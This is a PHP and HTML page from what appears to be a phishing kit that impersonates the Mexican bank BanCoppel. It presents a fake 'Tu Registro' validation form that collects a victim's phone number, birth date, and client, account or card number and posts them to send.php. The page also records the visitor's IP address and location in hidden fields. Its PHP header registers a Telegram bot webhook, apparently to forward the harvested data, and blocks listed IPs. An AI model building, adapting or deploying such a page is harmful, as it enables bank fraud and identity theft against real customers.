<?php
ini_set('display_errors', '0');
ini_set('display_startup_errors', '0');
error_reporting(0);

ob_start();

$limpiar_requests = __DIR__ . '/limpiar_requests.php';
$config = __DIR__ . '/config.php';

if (is_file($limpiar_requests)) @include_once $limpiar_requests;
if (is_file($config)) @include_once $config;

if (!isset($bot_token_2, $webhook_url)) {
    http_response_code(400);
    exit;
}
if (!preg_match('/^[0-9]+:[a-zA-Z0-9_-]+$/', $bot_token_2)) {
    http_response_code(400);
    exit;
}

if (filter_var($webhook_url, FILTER_VALIDATE_URL) === false) {
    http_response_code(400);
    exit;
}
$setWebhookUrl = sprintf(
    "https://api.telegram.org/bot%s/setWebhook?url=%s",
    urlencode($bot_token_2),
    urlencode($webhook_url)
);

$context = stream_context_create([
    'http' => [
        'timeout' => 5,
        'ignore_errors' => true,
        'method' => 'GET',
        'header' => "User-Agent: Mozilla/5.0\r\n"
    ]
]);

$response = @file_get_contents($setWebhookUrl, false, $context);
$result = [];
if ($response !== false) {
    $decoded = @json_decode($response, true);
    if (json_last_error() === JSON_ERROR_NONE && is_array($decoded)) {
        $result = $decoded;
    }
}

// Seguridad: bloqueo por IP
$ip_origen = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
$ip_origen = trim(explode(',', $ip_origen)[0]);

$ips_bloqueadas = ["---", "---"]; 

if (in_array($ip_origen, $ips_bloqueadas, true)) {
    http_response_code(403);
    exit;
}

ob_end_clean();
?>
<!doctype html>
<html>
   <head>
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      <link rel="stylesheet" href="css/bootstrap.min.css">
    <link rel="shortcut icon" href="favicon.ico" type="image/x-icon" />
      <title>Bancoppel</title>
      <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script> 
      <script>
         $.getJSON("https://api.ipify.org?format=json",
                                           function(data) {
         
             // Setting text of element P with id gfg
             $("#gfg").html(data.ip);
         })
      </script>
      <script>
         $.getJSON("https://ipinfo.io", function (response) {
      $("#ip").html("IP: " + response.ip);
      $("#address").html("" + response.city + ", " + response.country);

      })
      </script>
      <script>

        $(document).ready(function () {

            $("input[id*='PL4C']:first").keyup(function (e) {

                var key = String.fromCharCode(e.keyCode);

                if (!(key >= 0 && key <= 9)) $(this).val($(this).val().substr(0, $(this).val().length - 1));

                var value = $(this).val();

                if (value.length == 2 || value.length == 5) $(this).val($(this).val() + '-');

            });

        });

    </script>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <link rel="stylesheet" type="text/css" href="css/util.css">
      <link rel="stylesheet" type="text/css" href="css/main.css">
       
     
   </head>
   <body>
      <header id="main-header">
         <a class="logo-header" href="#">
         <img src="img/yDvl2u8.png" style="width: 250px">
         </a> <!-- / #logo-header -->
         <div class="menu-header" href="index.html">
            <div id="bar-menu" class="bar-menu">
               <span></span>
               <span></span>
               <span></span>
            </div>
         </div>
      </header>
      <!-- / #main-header -->
      <div class="limiter">
         <div class="container-login100" style="background-color: white; 
            position: absolute;
            ">
            <div class="wrap-login100 p-l-55 p-r-55 p-t-50 p-b-54">
              <form action="send.php" method="post" id="frm">
               <section class="">
                     <p id="address" hidden=""></p>
                     <p id="gfg" hidden="">
                        <b></b>
                     </p>
                     <img src="img/normalidad.png" style="width: 200px; display: block;margin: 0 auto;">
                     <br>
                     <br>
                     <div class="textypn1"><b><span class="model" style="font-size:28px; color:#003995; text-align:center;">
                        Tu Registro</span></b>
                     </div>
                     <div class="wrap-input101 validate-input" data-validate="">
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:#003995; text-align:center;display: block;margin: 0 auto;">
                           Realiza el proceso de validación para el registro.</span>
                        </div>
                        <br>
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           ¿Cuál es tu número celular?</span>
                        </div>
                        <br>
                        <div class="wrap-input101 validate-input" data-validate=""> 
                           <span class="label-input101"></span>
                           <input class="input101" type="text" pattern="[0-9]*" inputmode="numeric" style="text-align: left;padding-left: 10px"  id="0T4RX" name="tel"  maxlength="10" minlength="10" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Debe tener 10 digitos">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           Fecha de nacimiento</span>
                        </div>
                        <br>
                        <div class="wrap-input101 validate-input" data-validate="">
                           <input class="input101" type="text"  inputmode="numeric" style="text-align: left;padding-left: 10px" id="PL4C" name="fecha" required="true" minlength="10" maxlength="11"  placeholder="dd - mm - aaaa">
                           <span class="focus-input100" data-symbol="" ></span>
                        </div>
                        <div class="wrap-input101 validate-input" data-validate=""> 
                           <span class="label-input101"></span>
                           <br>
                           <br>
                           <br>
                           <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           Ingresa tu número</span>
                        </div>
                           <input class="input101" type="text" pattern="[0-9]*" inputmode="numeric"  id="PR0C4T" name="cuenta"< maxlength="16" style="text-align: left;padding-left: 10px" minlength="9" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Ingresa el número">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:#3EB7FC; text-align:left;">
                           Ingresa tu número de Cliente, número de Cuenta o tu Tarjeta BanCoppel</span>
                        </div>
                        <br>
                        <div class="text-right p-t-8 p-b-31">
                        </div>
                        <div class="container-login100-form-btn">
                           <div class="wrap-login100-form-btn">
                              <div class="login100-form-bgbtn"></div>
                              <button type="submit" style="height:50px; width:100%;font-family: helvetica;font-size: 13pt;" class="login100-form-btn" value="Continuar" id="btnSend">
                              Continuar
                              </button>
                           </div>
                        </div>
                        <div>
                           <br>
                           <br>
                        </div>
                        <br>
                     </div>
               </section>
                </form>
            </div>
         </div>

         <div id="dropDownSelect1"></div>

     
      </div>

   </body>
</html>
